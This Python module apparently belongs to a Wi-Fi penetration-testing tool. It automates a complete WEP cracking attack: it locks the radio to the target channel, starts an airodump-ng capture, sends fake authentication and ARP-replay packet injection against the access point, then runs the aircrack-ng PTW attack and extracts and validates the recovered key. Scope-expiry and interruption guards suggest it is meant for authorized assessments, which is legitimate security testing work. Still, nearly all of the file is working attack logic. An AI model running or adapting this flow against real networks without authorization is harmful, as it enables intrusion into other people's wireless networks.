"""WEP PTW / ARP-replay capture and crack flow."""

from __future__ import annotations

from datetime import datetime
from pathlib import Path
import re
import string
import subprocess
import time
from typing import Optional

from rich import box
from rich.live import Live
from rich.table import Table

from adapters.system_tools import terminate_process
from app.safety import sanitize_filename
from app.services.attacks.capture_guard import CaptureGuard, report_interruption, report_scope_expired
from app.services.attacks.handshake_engine import spawn_process
from app.services.runtime_helpers import require_selected_network
from app.ui import BORDER_STYLE, render_playbook_panel
from app.ui.components import safe
from attacks.commands import (
    aircrack_wep_ptw,
    airodump_capture,
    aireplay_arp_replay,
    aireplay_fake_auth,
)
from attacks.parsers import extract_wifi_password
from config import HANDSHAKE_DIR
from wifi.playbook import recommend_assessment

WEP_COLLECT_SECONDS = 120
WEP_FAKE_AUTH_TIMEOUT_SECONDS = 15
WEP_CRACK_TIMEOUT_SECONDS = 120

_IV_PATTERN = re.compile(r"([\d,]+)\s+IVs?", re.IGNORECASE)
_KEY_FOUND_PATTERN = re.compile(r"KEY FOUND!?\s*\[\s*([^\]]+?)\s*\]", re.IGNORECASE)


def is_valid_wep_key(key: Optional[str]) -> bool:
    """Return True for a 5/13-character ASCII or 10/26-character hex WEP key."""
    text = str(key or "")
    length = len(text)
    if length in (5, 13):
        return all(0x20 <= ord(char) <= 0x7E for char in text)
    if length in (10, 26):
        return all(char in string.hexdigits for char in text)
    return False


def wep_capture_path(
    ssid: object,
    bssid: str,
    *,
    when: Optional[datetime] = None,
) -> Path:
    """Return the per-target airodump output prefix under ``handshake/wep``."""
    timestamp = (when or datetime.now()).strftime("%Y%m%d_%H%M%S")
    safe_ssid = sanitize_filename(ssid, fallback="network")
    return HANDSHAKE_DIR / "wep" / f"{safe_ssid}_{bssid}_{timestamp}"


def parse_iv_progress(output: str) -> int:
    """Return the highest IV count mentioned by aircrack-ng, or 0."""
    counts = [int(match.replace(",", "")) for match in _IV_PATTERN.findall(output or "")]
    return max(counts) if counts else 0


def extract_wep_key(output: str) -> Optional[str]:
    """Parse a WEP key from aircrack-ng output and validate its length/format."""
    password = extract_wifi_password(output)
    if is_valid_wep_key(password):
        return password
    match = _KEY_FOUND_PATTERN.search(output or "")
    if match:
        candidate = match.group(1).strip()
        if is_valid_wep_key(candidate):
            return candidate
    return None


def locate_capture_file(prefix: Path) -> Optional[Path]:
    """Return airodump's first capture file for ``prefix`` when present."""
    direct = prefix.parent / f"{prefix.name}-01.cap"
    if direct.is_file():
        return direct
    candidates = sorted(prefix.parent.glob(f"{prefix.name}-*.cap"))
    return candidates[0] if candidates else None


def run_one_shot(app, command: list[str], *, timeout: float) -> bool:
    """Run a one-shot tool through the shared runner; report whether it succeeded."""
    try:
        result = app.command_runner.run(
            command,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=timeout,
        )
    except (subprocess.TimeoutExpired, OSError, RuntimeError, ValueError) as exc:
        app.logger.error("WEP tool %s failed: %s", command[0], exc)
        return False
    return bool(getattr(result, "ok", getattr(result, "returncode", 1) == 0))


def collect_ivs(
    app,
    interface: str,
    bssid: str,
    capture_prefix: Path,
    *,
    seconds: float,
    guard=None,
) -> None:
    """Run ARP replay while airodump writes IVs, showing a bounded live status.

    ``capture_prefix`` is kept for callers that log where the IVs land; the
    window itself only needs the interface, the target and the deadline.
    """
    del capture_prefix  # the CSV/IV file is produced by airodump-ng itself
    replay = None
    try:
        replay = spawn_process(
            app,
            aireplay_arp_replay(interface, bssid=bssid),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if replay is None:
            app.console.print("[warning]ARP replay could not start; collecting passive IVs only.[/]")
        started = time.monotonic()
        with Live(_iv_status_table(0, seconds), refresh_per_second=2) as live:
            while time.monotonic() - started < seconds:
                elapsed = time.monotonic() - started
                live.update(_iv_status_table(elapsed, seconds))
                if guard is not None and guard.lost():
                    app.console.print("\n[bold red]Adapter changed; stopping IV collection.[/]")
                    break
                if guard is not None and guard.expired():
                    report_scope_expired(app, guard)
                    break
                if replay is not None and replay.poll() is not None:
                    app.console.print("\n[warning]aireplay-ng exited; keeping the capture window open.[/]")
                    replay = None
                time.sleep(0.5)
    finally:
        terminate_process(replay)


def _iv_status_table(elapsed: float, total: float) -> Table:
    table = Table(box=box.MINIMAL, border_style=BORDER_STYLE)
    table.add_column("Elapsed", style="yellow", justify="right")
    table.add_column("Window", style="green", justify="right")
    table.add_column("Status", style="cyan")
    table.add_row(f"{int(elapsed)}s", f"{int(total)}s", "ARP replay + IV collection")
    return table


def _crack_capture(
    app,
    capture_file: Path,
    *,
    bssid: str,
    essid: Optional[str],
) -> tuple[Optional[str], int]:
    """Run aircrack-ng PTW and return (validated key, IV count)."""
    try:
        result = app.command_runner.run(
            aircrack_wep_ptw(capture_file, bssid=bssid, essid=essid),
            capture_output=True,
            text=True,
            timeout=WEP_CRACK_TIMEOUT_SECONDS,
        )
    except (subprocess.TimeoutExpired, OSError, RuntimeError, ValueError) as exc:
        app.logger.error(f"WEP crack failed: {exc}")
        return None, 0
    output = f"{getattr(result, 'stdout', '') or ''}\n{getattr(result, 'stderr', '') or ''}"
    return extract_wep_key(output), parse_iv_progress(output)


def _render_result(
    app,
    *,
    network: dict,
    bssid: str,
    channel: int,
    capture_file: Optional[Path],
    key: Optional[str],
    iv_count: int,
) -> None:
    table = Table(
        show_header=True,
        header_style="bold magenta",
        box=box.MINIMAL,
        border_style=BORDER_STYLE,
        title="[bold blue]WEP attack result[/]",
    )
    table.add_column("Target", style="cyan")
    table.add_column("Channel", style="green")
    table.add_column("Capture", style="white")
    table.add_column("IVs", style="yellow", justify="right")
    table.add_column("Key", style="green")
    table.add_row(
        f"{safe(network.get('ssid', 'Unknown'))} ({safe(bssid)})",
        str(channel),
        str(capture_file) if capture_file else "not found",
        str(iv_count),
        key if key else "[error]not recovered[/]",
    )
    app.console.print(table)
    if key:
        app.console.print("[bold green]WEP key recovered and validated.[/]")
    else:
        kept = f" at {capture_file}" if capture_file else ""
        app.console.print(
            f"[bold yellow]No valid WEP key was recovered. The capture was kept{kept} "
            "for a manual retry.[/]"
        )


def run_wep_attack(app) -> None:
    """Capture WEP IVs with fake auth + ARP replay and run the PTW attack."""
    record = require_selected_network(app)
    if not record:
        return
    bssid, network = record
    playbook = recommend_assessment(network)
    render_playbook_panel(app.console, playbook)

    interface = app.interface_name
    try:
        monitor = app.wifi_adapter.is_monitor_mode(interface)
    except (OSError, RuntimeError) as exc:
        app.logger.warning(f"Adapter mode probe failed: {exc}")
        monitor = False
    if not monitor:
        app.console.print(
            f"[error]{interface} is not in monitor mode. Enable monitor mode for the "
            "capture radio before starting the WEP module.[/]"
        )
        return

    channel = int(network.get("channel") or 0)
    if channel <= 0:
        app.console.print("[error]Target channel is unknown; rescan before the WEP attack.[/]")
        return

    lock_result = app.command_runner.set_wireless_channel(interface, channel)
    if not getattr(lock_result, "ok", False) and not getattr(lock_result, "dry_run", False):
        app.console.print(
            f"[error]Could not lock {interface} to channel {channel}; WEP capture aborted.[/]"
        )
        return

    prefix = wep_capture_path(network.get("ssid"), bssid)
    prefix.parent.mkdir(parents=True, exist_ok=True)
    capture_file: Optional[Path] = None
    key: Optional[str] = None
    iv_count = 0
    dump_proc = None
    guard = CaptureGuard(app, scope=getattr(app.logger, "scope", None))
    guard.start()

    try:
        dump_proc = spawn_process(
            app,
            airodump_capture(
                interface,
                channel=channel,
                bssid=bssid,
                output_prefix=prefix,
            ),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if dump_proc is None:
            app.console.print("[warning]airodump-ng capture could not start.[/]")
            return

        app.console.print("[info]Sending fake authentication...[/]")
        if not run_one_shot(
            app,
            aireplay_fake_auth(interface, bssid=bssid),
            timeout=WEP_FAKE_AUTH_TIMEOUT_SECONDS,
        ):
            app.console.print(
                "[warning]Fake authentication did not confirm; ARP replay may fail until the "
                "AP accepts association.[/]"
            )
        if guard.lost():
            report_interruption(app, guard)
        elif guard.expired():
            report_scope_expired(app, guard)
        else:
            app.console.print(
                f"[info]Collecting IVs for {int(WEP_COLLECT_SECONDS)} s with ARP replay...[/]"
            )
            collect_ivs(app, interface, bssid, prefix, seconds=WEP_COLLECT_SECONDS, guard=guard)
    except KeyboardInterrupt:
        app.console.print("\n[bold yellow]WEP capture stopped by user; trying PTW on the capture.[/]")
    finally:
        guard.stop()
        terminate_process(dump_proc)
        capture_file = locate_capture_file(prefix)
        if capture_file is not None:
            key, iv_count = _crack_capture(
                app,
                capture_file,
                bssid=bssid,
                essid=network.get("ssid") or None,
            )
        _render_result(
            app,
            network=network,
            bssid=bssid,
            channel=channel,
            capture_file=capture_file,
            key=key,
            iv_count=iv_count,
        )
        app.logger.info(
            "WEP attack completed: %s",
            "key recovered" if key else "no key recovered",
        )
        guard.record(
            "wep_ptw",
            bssid,
            "recovered" if key else "failed",
            f"{iv_count} IVs, capture {capture_file or 'none'}",
        )
        app.current_menu = "attack"
